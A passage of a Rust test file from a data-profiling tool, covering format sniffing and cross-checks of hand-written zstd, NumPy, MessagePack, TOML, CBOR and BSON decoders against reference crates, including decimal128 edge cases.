    // A real zip with none of the three signals - a generic zip file,
    // not any format this tool reads - must not match anything.
    let mut plain_zip = b"PK\x03\x04".to_vec();
    plain_zip.extend_from_slice(b"...just some unrelated archived file...");
    assert!(sniff_bytes(&plain_zip).is_none());
}

#[test]
fn sniff_format_recognizes_json_and_xml_leading_characters() {
    sniff_matches(br#"{"a": 1}"#, "json");
    sniff_matches(b"[1, 2, 3]", "json");
    sniff_matches(b"  \n  {\"a\": 1}", "json"); // leading whitespace tolerated
    sniff_matches(b"<?xml version=\"1.0\"?><root/>", "xml");
    sniff_matches(b"<root><child/></root>", "xml");

    // An RFC 3164 syslog line also opens with '<', but followed by a
    // PRI digit, never a legal XML tag-name start - must not match.
    assert!(sniff_bytes(b"<34>Oct 11 22:14:15 mymachine su: some message").is_none());
}

#[test]
fn sniff_format_returns_none_for_plain_text_and_empty_files() {
    assert!(sniff_bytes(b"").is_none());
    assert!(sniff_bytes(b"just,some,csv,like,text\n1,2,3,4,5").is_none());
    // TOML-shaped, deliberately not sniffed - see sniff_format's doc comment.
    assert!(sniff_bytes(b"key = value\nother_key = 1").is_none());
    assert!(sniff_bytes(b"random garbage that is not any format").is_none());
}

/// Cross-verification oracle for the hand-rolled zstd decoder
/// (`zstd_support` - see Cargo.toml) against the real `zstd` crate,
/// kept as a dev-only dependency for exactly this purpose. Covers
/// every block/table shape this project's own fixtures happen to
/// produce: `sample.csv.zst`-class small files (typically all-Raw or
/// all-RLE blocks with Predefined sequence tables), and
/// `edge_zstd_dynamic_tables.csv.zst`, large/varied enough that the
/// real `zstd` CLI reaches for FSE_Compressed sequence tables and a
/// genuinely FSE-compressed Huffman weight list - the exact code path
/// a real, previously-uncaught bug in this project's own
/// `fse_read_ncount` (an off-by-one in the accuracy-log recompute,
/// only wrong when `remaining` lands exactly on a power of 2) was
/// found through, the same "small fixtures alone don't stress this"
/// lesson every other hand-roll in this file has already hit at least
/// once.
#[cfg(feature = "zstd")]
#[test]
fn zstd_reader_matches_the_zstd_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.csv.zst",
        "tests/fixtures/nested.jsonl.zst",
        "tests/fixtures/edge_zstd_dynamic_tables.csv.zst",
    ] {
        let compressed = std::fs::read(f).unwrap_or_else(|e| panic!("{f}: {e}"));
        let mine = zstd_support::zstd_decompress(compressed.as_slice())
            .unwrap_or_else(|e| panic!("{f}: hand-rolled decoder failed: {e:?}"));
        let theirs = zstd::stream::decode_all(compressed.as_slice())
            .unwrap_or_else(|e| panic!("{f}: reference `zstd` crate failed: {e}"));
        assert_eq!(mine, theirs, "{f}: decompressed bytes differ");
    }
}

/// Test-only: `npyz` is a dev-dependency now (see Cargo.toml and
/// docs/history's Dependency footprint section) - `npy_support`'s own
/// hand-rolled header/dtype parser replaced it at runtime, so this
/// function's only remaining job is producing the "expected" side of
/// `npy_reader_matches_the_npyz_crate_output_exactly`. A near-verbatim
/// copy of what `columns_from_npy_reader` used to be before that
/// module replaced it.
#[cfg(all(test, feature = "npy"))]
fn columns_from_npy_via_npyz<R: std::io::Read>(
    npy: npyz::NpyFile<R>,
    n_samples: usize,
) -> Vec<ColumnProfile> {
    fn read_uint(bytes: &[u8], big_endian: bool) -> Option<u64> {
        Some(match bytes.len() {
            1 => bytes[0] as u64,
            2 => {
                let b: [u8; 2] = bytes.try_into().ok()?;
                if big_endian {
                    u16::from_be_bytes(b)
                } else {
                    u16::from_le_bytes(b)
                }
                .into()
            }
            4 => {
                let b: [u8; 4] = bytes.try_into().ok()?;
                if big_endian {
                    u32::from_be_bytes(b)
                } else {
                    u32::from_le_bytes(b)
                }
                .into()
            }
            8 => {
                let b: [u8; 8] = bytes.try_into().ok()?;
                if big_endian {
                    u64::from_be_bytes(b)
                } else {
                    u64::from_le_bytes(b)
                }
            }
            _ => return None,
        })
    }
    fn hex(bytes: &[u8]) -> String {
        bytes.iter().map(|b| format!("{b:02x}")).collect()
    }
    fn scalar_to_string(ty: &npyz::TypeStr, bytes: &[u8]) -> String {
        use npyz::{Endianness, TypeChar};
        let big_endian = ty.endianness() == Endianness::Big;
        match ty.type_char() {
            TypeChar::Bool => (bytes.first() == Some(&1)).to_string(),
            TypeChar::Int => match (bytes.len(), read_uint(bytes, big_endian)) {
                (1, Some(v)) => (v as u8 as i8).to_string(),
                (2, Some(v)) => (v as u16 as i16).to_string(),
                (4, Some(v)) => (v as u32 as i32).to_string(),
                (8, Some(v)) => (v as i64).to_string(),
                _ => hex(bytes),
            },
            TypeChar::Uint | TypeChar::TimeDelta | TypeChar::DateTime => {
                read_uint(bytes, big_endian).map_or_else(|| hex(bytes), |v| v.to_string())
            }
            TypeChar::Float => match bytes.len() {
                4 => {
                    let b: [u8; 4] = bytes.try_into().unwrap();
                    if big_endian {
                        f32::from_be_bytes(b)
                    } else {
                        f32::from_le_bytes(b)
                    }
                    .to_string()
                }
                8 => {
                    let b: [u8; 8] = bytes.try_into().unwrap();
                    if big_endian {
                        f64::from_be_bytes(b)
                    } else {
                        f64::from_le_bytes(b)
                    }
                    .to_string()
                }
                _ => hex(bytes),
            },
            TypeChar::ByteStr => {
                let trimmed = bytes.split(|&b| b == 0).next().unwrap_or(bytes);
                String::from_utf8_lossy(trimmed).into_owned()
            }
            TypeChar::UnicodeStr => {
                let mut s = String::new();
                for chunk in bytes.chunks_exact(4) {
                    let code = read_uint(chunk, big_endian).unwrap_or(0) as u32;
                    if code == 0 {
                        break;
                    }
                    if let Some(c) = char::from_u32(code) {
                        s.push(c);
                    }
                }
                s
            }
            _ => hex(bytes),
        }
    }
    fn value_to_string(dtype: &npyz::DType, bytes: &[u8]) -> String {
        match dtype {
            npyz::DType::Plain(ty) => scalar_to_string(ty, bytes),
            npyz::DType::Array(n, inner) => {
                let Some(elem_size) = inner.num_bytes() else {
                    return hex(bytes);
                };
                (0..*n as usize)
                    .filter_map(|i| bytes.get(i * elem_size..(i + 1) * elem_size))
                    .map(|chunk| value_to_string(inner, chunk))
                    .collect::<Vec<_>>()
                    .join(";")
            }
            npyz::DType::Record(_) => hex(bytes),
        }
    }
    fn type_label(dtype: &npyz::DType) -> String {
        use npyz::TypeChar;
        match dtype {
            npyz::DType::Plain(ty) => match ty.type_char() {
                TypeChar::Bool => "bool".to_string(),
                TypeChar::Int | TypeChar::Uint => "i64".to_string(),
                TypeChar::Float => "f64".to_string(),
                TypeChar::ByteStr | TypeChar::UnicodeStr => "String".to_string(),
                TypeChar::TimeDelta | TypeChar::DateTime => "Timestamp".to_string(),
                TypeChar::Complex => "Complex".to_string(),
                TypeChar::RawData => "Bytes".to_string(),
                _ => "Object".to_string(),
            },
            npyz::DType::Array(_, inner) => format!("Vec<{}>", type_label(inner)),
            npyz::DType::Record(_) => "Struct".to_string(),
        }
    }

    let header = npy.header().clone();
    let dtype = header.dtype();
    let shape = header.shape().to_vec();
    let order = header.order();
    let mut reader = npy.into_inner();

    let fields: Vec<npyz::Field> = match &dtype {
        npyz::DType::Record(fields) => fields.clone(),
        other => vec![npyz::Field {
            name: "value".to_string(),
            dtype: other.clone(),
        }],
    };
    let is_record = matches!(dtype, npyz::DType::Record(_));
    let n_cols = if is_record {
        1
    } else {
        match shape.len() {
            0 | 1 => 1,
            2 => shape[1] as usize,
            n => panic!("oracle doesn't support {n}-dimensional plain arrays"),
        }
    };
    let n_rows = shape.first().copied().unwrap_or(1) as usize;
    let field_sizes: Vec<usize> = fields
        .iter()
        .map(|f| f.dtype.num_bytes().unwrap())
        .collect();
    let mut columns: Vec<Vec<String>> =
        vec![Vec::new(); if is_record { fields.len() } else { n_cols }];

    if is_record {
        let record_size: usize = field_sizes.iter().sum();
        let mut buf = vec![0u8; record_size];
        for _ in 0..n_rows {
            std::io::Read::read_exact(&mut reader, &mut buf).unwrap();
            let mut offset = 0;
            for (col_idx, (field, size)) in fields.iter().zip(&field_sizes).enumerate() {
                columns[col_idx].push(value_to_string(&field.dtype, &buf[offset..offset + size]));
                offset += size;
            }
        }
    } else {
        let elem_size = field_sizes[0];
        let total_elems = n_rows * n_cols;
        let mut buf = vec![0u8; total_elems * elem_size];
        std::io::Read::read_exact(&mut reader, &mut buf).unwrap();
        for row in 0..n_rows {
            for (col_idx, column) in columns.iter_mut().enumerate() {
                let flat_index = match order {
                    npyz::Order::C => row * n_cols + col_idx,
                    npyz::Order::Fortran => col_idx * n_rows + row,
                };
                let start = flat_index * elem_size;
                column.push(value_to_string(
                    &fields[0].dtype,
                    &buf[start..start + elem_size],
                ));
            }
        }
    }

    let names: Vec<String> = if is_record {
        fields.iter().map(|f| f.name.clone()).collect()
    } else if n_cols == 1 {
        vec!["value".to_string()]
    } else {
        (0..n_cols).map(|i| format!("col_{i}")).collect()
    };
    let current_types: Vec<String> = if is_record {
        fields.iter().map(|f| type_label(&f.dtype)).collect()
    } else {
        vec![type_label(&fields[0].dtype); n_cols]
    };

    names
        .into_iter()
        .zip(current_types)
        .zip(columns)
        .map(|((name, current_type), values)| {
            let total = values.len();
            profile_column(
                ColumnInput {
                    name,
                    current_type,
                    raw_values: values,
                    total,
                    skip_heuristics: false,
                },
                n_samples,
            )
        })
        .collect()
}

/// Cross-verification oracle for the hand-rolled NumPy `.npy`/`.npz`
/// reader (`npy_support` - see Cargo.toml) against the real `npyz`
/// crate, kept as a dev-only dependency for exactly this purpose.
/// Covers a plain scalar array, a structured (record) array with a
/// fixed-width byte-string field, and a Fortran-order 2D array - the
/// three shapes that exercise every branch of `columns_from_npy_reader`
/// (plain-vs-record dispatch, and the C-vs-Fortran flat-index formula).
#[cfg(feature = "npy")]
#[test]
fn npy_reader_matches_the_npyz_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample_matrix.npy",
        "tests/fixtures/sample_structured.npy",
        "tests/fixtures/type_detection.npy",
        "tests/fixtures/edge_npy_big_endian_and_subarray.npy",
    ] {
        let path = Path::new(f);
        let mine = npy_support::columns_from_npy(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));

        let file = std::fs::File::open(path).unwrap();
        let npy = npyz::NpyFile::new(std::io::BufReader::new(file)).unwrap();
        let theirs = columns_from_npy_via_npyz(npy, 100);

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Same cross-verification, for `.npz` - exercises the ZIP/DEFLATE
/// path (`zip_support::ZipArchive`) that standalone `.npy` files never
/// touch, including a `savez_compressed`-produced archive whose
/// entries are genuinely DEFLATE-compressed rather than stored.
#[cfg(feature = "npy")]
#[test]
fn npz_reader_matches_the_npyz_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.npz",
        "tests/fixtures/type_detection.npz",
    ] {
        let path = Path::new(f);
        let mine = npy_support::columns_from_npz(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));

        let mut archive = npyz::npz::NpzArchive::open(path).unwrap();
        let names: Vec<String> = archive.array_names().map(str::to_string).collect();
        for name in names {
            let npy = archive.by_name(&name).unwrap().unwrap();
            let theirs = columns_from_npy_via_npyz(npy, 100);
            let (_, mine_cols) = mine.iter().find(|(n, _)| n == &name).unwrap();
            assert_eq!(
                mine_cols.iter().map(|c| &c.name).collect::<Vec<_>>(),
                theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
                "{f} array '{name}': column names differ"
            );
            for (m, t) in mine_cols.iter().zip(theirs.iter()) {
                assert_eq!(
                    m.sample_values, t.sample_values,
                    "{f} array '{name}' col '{}': sample_values",
                    m.name
                );
            }
        }
    }
}

/// Test-only: `rmpv`/`rmp` are dev-dependencies now (see Cargo.toml
/// and docs/history's Dependency footprint section) - `msgpack_support`'s
/// own hand-rolled decoder replaced them at runtime, so this
/// function's only remaining job is producing the "expected" side of
/// `msgpack_reader_matches_the_rmpv_crate_output_exactly`. A near-
/// verbatim copy of what `columns_from_msgpack` used to be before
/// that module replaced it.
#[cfg(all(test, feature = "msgpack"))]
fn columns_from_msgpack_via_rmpv(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    use std::io::BufRead;

    fn key_to_string(k: &rmpv::Value) -> String {
        if let rmpv::Value::String(s) = k
            && let Some(s) = s.as_str()
        {
            return s.to_string();
        }
        value_to_json(k).to_string()
    }
    fn value_to_json(v: &rmpv::Value) -> JsonValue {
        use rmpv::Value as MpValue;
        match v {
            MpValue::Nil => JsonValue::Null,
            MpValue::Boolean(b) => JsonValue::Bool(*b),
            MpValue::Integer(i) => i
                .as_i64()
                .map(JsonValue::from)
                .or_else(|| i.as_u64().map(JsonValue::from))
                .unwrap_or(JsonValue::Null),
            MpValue::F32(f) => json_support::Number::from_f64(f64::from(*f))
                .map_or(JsonValue::Null, JsonValue::Number),
            MpValue::F64(f) => {
                json_support::Number::from_f64(*f).map_or(JsonValue::Null, JsonValue::Number)
            }
            MpValue::String(s) => JsonValue::String(match s.as_str() {
                Some(s) => s.to_string(),
                None => s.as_bytes().iter().map(|b| format!("{b:02x}")).collect(),
            }),
            MpValue::Binary(b) => {
                JsonValue::String(b.iter().map(|byte| format!("{byte:02x}")).collect())
            }
            MpValue::Array(items) => JsonValue::Array(items.iter().map(value_to_json).collect()),
            MpValue::Map(pairs) => JsonValue::Object(
                pairs
                    .iter()
                    .map(|(k, v)| (key_to_string(k), value_to_json(v)))
                    .collect(),
            ),
            MpValue::Ext(kind, data) => {
                JsonValue::String(format!("ext({kind}, {} bytes)", data.len()))
            }
        }
    }

    let file = std::fs::File::open(path)?;
    let mut reader = std::io::BufReader::new(file);
    let mut top_values = Vec::new();
    while !reader.fill_buf()?.is_empty() {
        top_values.push(rmpv::decode::read_value(&mut reader)?);
    }
    let values: Vec<rmpv::Value> = if top_values.len() == 1 {
        match top_values.into_iter().next().unwrap() {
            rmpv::Value::Array(items) => items,
            other => vec![other],
        }
    } else {
        top_values
    };
    let values: Vec<JsonValue> = values.iter().map(value_to_json).collect();

    if values.iter().all(JsonValue::is_object) {
        let records: Vec<json_support::Map> = values
            .into_iter()
            .map(|v| match v {
                JsonValue::Object(m) => m,
                _ => unreachable!(),
            })
            .collect();
        Ok(profile_json_records(&records, n_samples))
    } else {
        let total = values.len();
        let refs: Vec<&JsonValue> = values.iter().filter(|v| !v.is_null()).collect();
        Ok(profile_json_path(
            "value".to_string(),
            total,
            refs,
            n_samples,
        ))
    }
}

/// Cross-verification oracle for the hand-rolled MessagePack decoder
/// (`msgpack_support` - see Cargo.toml) against the real `rmpv`
/// crate, kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "msgpack")]
#[test]
fn msgpack_reader_matches_the_rmpv_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.msgpack",
        "tests/fixtures/type_detection.msgpack",
        "tests/fixtures/edge_msgpack_scalar_array.msgpack",
        "tests/fixtures/malformed_garbage.msgpack",
        "tests/fixtures/edge_msgpack_wide_markers.msgpack",
    ] {
        let path = Path::new(f);
        let mine = msgpack_support::columns_from_msgpack(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_msgpack_via_rmpv(path, 100)
            .unwrap_or_else(|e| panic!("{f}: rmpv-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Test-only: `toml` is a dev-dependency now (see Cargo.toml and
/// docs/history's Dependency footprint section) - `toml_support`'s own
/// hand-rolled parser replaced it at runtime, so this function's only
/// remaining job is producing the "expected" side of
/// `toml_reader_matches_the_toml_crate_output_exactly`. A near-
/// verbatim copy of what `columns_from_toml` used to be before that
/// module replaced it.
#[cfg(all(test, feature = "toml"))]
fn columns_from_toml_via_toml_crate(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    fn value_to_json(v: &toml::Value) -> JsonValue {
        match v {
            toml::Value::String(s) => JsonValue::String(s.clone()),
            toml::Value::Integer(i) => JsonValue::from(*i),
            toml::Value::Float(f) => {
                json_support::Number::from_f64(*f).map_or(JsonValue::Null, JsonValue::Number)
            }
            toml::Value::Boolean(b) => JsonValue::Bool(*b),
            toml::Value::Datetime(dt) => JsonValue::String(dt.to_string()),
            toml::Value::Array(items) => {
                JsonValue::Array(items.iter().map(value_to_json).collect())
            }
            toml::Value::Table(t) => JsonValue::Object(
                t.iter()
                    .map(|(k, v)| (k.clone(), value_to_json(v)))
                    .collect(),
            ),
        }
    }
    let content = fs::read_to_string(path)?;
    let value: toml::Value = toml::from_str(&content)?;
    let record = match value_to_json(&value) {
        JsonValue::Object(m) => m,
        _ => bail!("expected a TOML document with top-level key-value pairs in {path:?}"),
    };
    Ok(profile_json_records(&[record], n_samples))
}

/// Cross-verification oracle for the hand-rolled TOML parser
/// (`toml_support` - see Cargo.toml) against the real `toml` crate,
/// kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "toml")]
#[test]
fn toml_reader_matches_the_toml_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.toml",
        "tests/fixtures/type_detection.toml",
        "tests/fixtures/edge_toml_v1_1_features.toml",
    ] {
        let path = Path::new(f);
        if !path.exists() {
            continue;
        }
        let mine = toml_support::columns_from_toml(path, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_toml_via_toml_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: toml-crate-based oracle failed: {e:?}"));

        // Column *order* is deliberately not compared: this reader's
        // own `Map` is insertion-ordered (see docs/history's Dependency
        // footprint section on `serde`/`serde_json`), while the real
        // `toml` crate's `Table` stays `BTreeMap`-backed (alphabetical)
        // without its own `preserve_order` feature - a real, disclosed
        // divergence, not a bug. Sorting both name lists first proves
        // the two readers still agree on *which* columns exist and
        // what each one's values resolve to, matching by name rather
        // than position.
        let mut mine_names: Vec<&String> = mine.iter().map(|c| &c.name).collect();
        let mut their_names: Vec<&String> = theirs.iter().map(|c| &c.name).collect();
        mine_names.sort();
        their_names.sort();
        assert_eq!(mine_names, their_names, "{f}: column names differ");

        for m in &mine {
            let t = theirs
                .iter()
                .find(|t| t.name == m.name)
                .unwrap_or_else(|| panic!("{f}: column '{}' missing from oracle", m.name));
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values.len(),
                t.sample_values.len(),
                "{f} col '{}': sample_values count",
                m.name
            );
            for (ms, ts) in m.sample_values.iter().zip(t.sample_values.iter()) {
                assert!(
                    sample_values_structurally_match(ms, ts),
                    "{f} col '{}': sample_values differ: mine={ms:?} oracle={ts:?}",
                    m.name
                );
            }
        }
    }
}

/// A `sample_values` entry is either a plain scalar string or a
/// compact-JSON-stringified nested object/array (`profile_json_path`'s
/// own rendering of a `Vec<T>`/object-typed sample). Plain string
/// equality is too strict once `Map` is insertion-ordered (see
/// docs/history's Dependency footprint section): this reader's own
/// `Display` for `Value::Object` renders keys in source order, while
/// the real `toml` crate's `Table` stays `BTreeMap`-backed
/// (alphabetical) without its own `preserve_order` feature - a real,
/// disclosed divergence in *rendering*, not in the underlying data.
/// Parsing both sides back through this project's own JSON reader and
/// comparing via `Value`'s already-order-independent-on-objects
/// `PartialEq` proves the values themselves still agree; falling back
/// to plain string equality covers the (far more common) case where
/// the sample is a bare scalar, which isn't valid standalone JSON
/// text to begin with (an unquoted `alpha` isn't a JSON string).
#[cfg(feature = "toml")]
fn sample_values_structurally_match(mine: &str, theirs: &str) -> bool {
    match (json_support::from_str(mine), json_support::from_str(theirs)) {
        (Ok(m), Ok(t)) => m == t,
        _ => mine == theirs,
    }
}

/// Test-only: `ciborium` is a dev-dependency now (see Cargo.toml and
/// docs/history's Dependency footprint section) - `cbor_support`'s own
/// hand-rolled decoder replaced it at runtime, so this function's only
/// remaining job is producing the "expected" side of
/// `cbor_reader_matches_the_ciborium_crate_output_exactly`. A near-
/// verbatim copy of what `columns_from_cbor` used to be before that
/// module replaced it.
#[cfg(all(test, feature = "cbor"))]
fn columns_from_cbor_via_ciborium(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    use std::io::BufRead;

    fn key_to_string(k: &ciborium::Value) -> String {
        if let ciborium::Value::Text(s) = k {
            return s.clone();
        }
        match value_to_json(k) {
            JsonValue::String(s) => s,
            other => other.to_string(),
        }
    }
    fn value_to_json(v: &ciborium::Value) -> JsonValue {
        use ciborium::Value as CborValue;
        match v {
            CborValue::Null => JsonValue::Null,
            CborValue::Bool(b) => JsonValue::Bool(*b),
            CborValue::Integer(i) => i64::try_from(*i)
                .map(JsonValue::from)
                .unwrap_or_else(|_| JsonValue::String(i128::from(*i).to_string())),
            CborValue::Float(f) => {
                json_support::Number::from_f64(*f).map_or(JsonValue::Null, JsonValue::Number)
            }
            CborValue::Text(s) => JsonValue::String(s.clone()),
            CborValue::Bytes(b) => {
                JsonValue::String(b.iter().map(|byte| format!("{byte:02x}")).collect())
            }
            CborValue::Array(items) => JsonValue::Array(items.iter().map(value_to_json).collect()),
            CborValue::Map(pairs) => JsonValue::Object(
                pairs
                    .iter()
                    .map(|(k, v)| (key_to_string(k), value_to_json(v)))
                    .collect(),
            ),
            CborValue::Tag(tag, inner) => {
                let mut obj = json_support::Map::new();
                obj.insert(format!("tag({tag})"), value_to_json(inner));
                JsonValue::Object(obj)
            }
            _ => JsonValue::Null, // ciborium::Value is #[non_exhaustive]
        }
    }

    let file = std::fs::File::open(path)?;
    let mut reader = std::io::BufReader::new(file);
    let mut top_values: Vec<ciborium::Value> = Vec::new();
    while !reader.fill_buf()?.is_empty() {
        let v: ciborium::Value = ciborium::from_reader(&mut reader).map_err(|e| anyhow!("{e}"))?;
        top_values.push(v);
    }
    let values: Vec<ciborium::Value> = if top_values.len() == 1 {
        match top_values.into_iter().next().unwrap() {
            ciborium::Value::Array(items) => items,
            other => vec![other],
        }
    } else {
        top_values
    };
    let values: Vec<JsonValue> = values.iter().map(value_to_json).collect();

    if values.iter().all(JsonValue::is_object) {
        let records: Vec<json_support::Map> = values
            .into_iter()
            .map(|v| match v {
                JsonValue::Object(m) => m,
                _ => unreachable!(),
            })
            .collect();
        Ok(profile_json_records(&records, n_samples))
    } else {
        let total = values.len();
        let refs: Vec<&JsonValue> = values.iter().filter(|v| !v.is_null()).collect();
        Ok(profile_json_path(
            "value".to_string(),
            total,
            refs,
            n_samples,
        ))
    }
}

/// Cross-verification oracle for the hand-rolled CBOR decoder
/// (`cbor_support` - see Cargo.toml) against the real `ciborium` crate,
/// kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "cbor")]
#[test]
fn cbor_reader_matches_the_ciborium_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.cbor",
        "tests/fixtures/type_detection.cbor",
        "tests/fixtures/edge_cbor_scalar_array.cbor",
    ] {
        let path = Path::new(f);
        if !path.exists() {
            continue;
        }
        let mine = cbor_support::columns_from_cbor(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_cbor_via_ciborium(path, 100)
            .unwrap_or_else(|e| panic!("{f}: ciborium-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Direct edge-case coverage for `bson_support::decimal128_to_string`,
/// every expected string independently verified against MongoDB's own
/// `pymongo` driver (`bson.decimal128.Decimal128`) before being
/// trusted - not derived from this function's own arithmetic. Covers
/// zero and negative zero (a real, distinguishable difference this
/// project's own zero-rendering fix depends on), a typical positive
/// and negative fraction, the maximum and minimum finite magnitudes,
/// a 34-digit maximum-precision significand, both infinities, NaN,
/// and the combination-field range (24..=29) this function's own
/// third documented bug lives in - two raw-byte cases (one positive,
/// one negative-signed) built directly rather than through any
/// encoder, since no legitimate encoder can ever produce that range
/// (see this function's own doc comment), each cross-checked against
/// `pymongo`'s `Decimal128.from_bid` before being hardcoded here.
#[cfg(feature = "bson")]
#[test]
fn decimal128_to_string_matches_pymongo_across_edge_cases() {
    let cases: &[(&str, &str)] = &[
        ("00000000000000000000000000004030", "0"),
        ("00000000000000000000000000003c30", "0.00"),
        ("000000000000000000000000000040b0", "-0"),
        ("39300000000000000000000000003c30", "123.45"),
        ("01000000000000000000000000003ab0", "-0.001"),
        ("0000000000000000000000000000007c", "NaN"),
        ("00000000000000000000000000000078", "Infinity"),
        ("000000000000000000000000000000f8", "-Infinity"),
        (
            "ffffffff638e8d37c087adbe09edff5f",
            "9.999999999999999999999999999999999E+6144",
        ),
        (
            "ffffffff638e8d37c087adbe09edffdf",
            "-9.999999999999999999999999999999999E+6144",
        ),
        ("05000000000000000000000000000000", "5E-6176"),
        (
            "f2af967ed05c82de3297ff6fde3c4030",
            "1234567890123456789012345678901234",
        ),
        // Combination field forced into 24..=29 (the always-out-of-
        // range "leading digit 8/9" encoding) - see this function's
        // own doc comment for why every legitimate encoder avoids
        // this range, and why "0" (not a real 8/9-leading digit) is
        // the correct, reference-matched answer.
        ("6c080717373b819a068f32b7a6b38b6b", "0E-265"),
        ("78563412efbeadde00000000000032e8", "-0E-1980"),
    ];
    for (hex, expected) in cases {
        let bytes: Vec<u8> = (0..hex.len())
            .step_by(2)
            .map(|i| u8::from_str_radix(&hex[i..i + 2], 16).unwrap())
            .collect();
        let got = bson_support::decimal128_to_string(&bytes)
            .unwrap_or_else(|e| panic!("{hex}: decode failed: {e:?}"));
        assert_eq!(&got, expected, "bid {hex}");
    }
}

/// Test-only bridge from a real `bson::Bson` value tree (the official
/// MongoDB Rust driver's own dynamic value type) to this project's
/// `JsonValue`, matching `bson_support::decode_element_value`'s own
/// rendering conventions exactly (hex-dumped ObjectId/Binary, `/pat/
/// opts` regex notation, a Timestamp as a small `{t, i}` object, only
/// the code kept from JS-with-scope, `MinKey`/`MaxKey` as bare
/// strings) so the two can be compared value-for-value.
#[cfg(all(test, feature = "bson"))]
fn bson_value_to_json(v: &bson::Bson) -> JsonValue {
    use bson::Bson;
    match v {
        Bson::Double(f) => {
            json_support::Number::from_f64(*f).map_or(JsonValue::Null, JsonValue::Number)
        }
        Bson::String(s) => JsonValue::from(s.clone()),
        Bson::Array(items) => JsonValue::Array(items.iter().map(bson_value_to_json).collect()),
        Bson::Document(doc) => JsonValue::Object(
            doc.iter()
                .map(|(k, v)| (k.clone(), bson_value_to_json(v)))
                .collect(),
        ),
        Bson::Boolean(b) => JsonValue::from(*b),
        Bson::Null | Bson::Undefined => JsonValue::Null,
        Bson::RegularExpression(re) => JsonValue::from(format!("/{}/{}", re.pattern, re.options)),
        Bson::JavaScriptCode(s) => JsonValue::from(s.clone()),
        Bson::JavaScriptCodeWithScope(js) => JsonValue::from(js.code.clone()),
        Bson::Int32(i) => JsonValue::from(i64::from(*i)),
        Bson::Int64(i) => JsonValue::from(*i),
        Bson::Timestamp(ts) => {
            let mut m = json_support::Map::with_capacity(2);
            m.insert("t".to_string(), JsonValue::from(i64::from(ts.time)));
            m.insert("i".to_string(), JsonValue::from(i64::from(ts.increment)));
            JsonValue::from(m)
        }
        Bson::Binary(b) => JsonValue::from(
            b.bytes
                .iter()
                .map(|byte| format!("{byte:02x}"))
                .collect::<String>(),
        ),
        Bson::ObjectId(oid) => JsonValue::from(oid.to_string()),
        Bson::DateTime(dt) => EpochDateTime::from_unix_millis(dt.timestamp_millis())
            .map_or(JsonValue::Null, |d| JsonValue::from(d.format_t_frac(3))),
        Bson::Symbol(s) => JsonValue::from(s.clone()),
        Bson::Decimal128(d) => JsonValue::from(d.to_string()),
        Bson::MaxKey => JsonValue::from("MaxKey"),
        Bson::MinKey => JsonValue::from("MinKey"),
        Bson::DbPointer(_) => JsonValue::from("(dbpointer)"),
    }
}

/// Test-only: producing the "expected" side of `bson_reader_matches_
/// the_bson_crate_output_exactly` - reads a stream of concatenated
/// top-level documents via the real `bson` crate (kept as a dev-only
/// cross-verification oracle, see Cargo.toml) rather than this
/// project's own hand-rolled `bson_support`.
#[cfg(all(test, feature = "bson"))]
fn columns_from_bson_via_bson_crate(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    let file = fs::File::open(path)?;
    let mut reader = std::io::BufReader::new(file);
    let mut profiler = JsonRecordStreamProfiler::new(n_samples);
    loop {
        match bson::Document::from_reader(&mut reader) {
            Ok(doc) => profiler.push(&bson_value_to_json(&bson::Bson::Document(doc))),
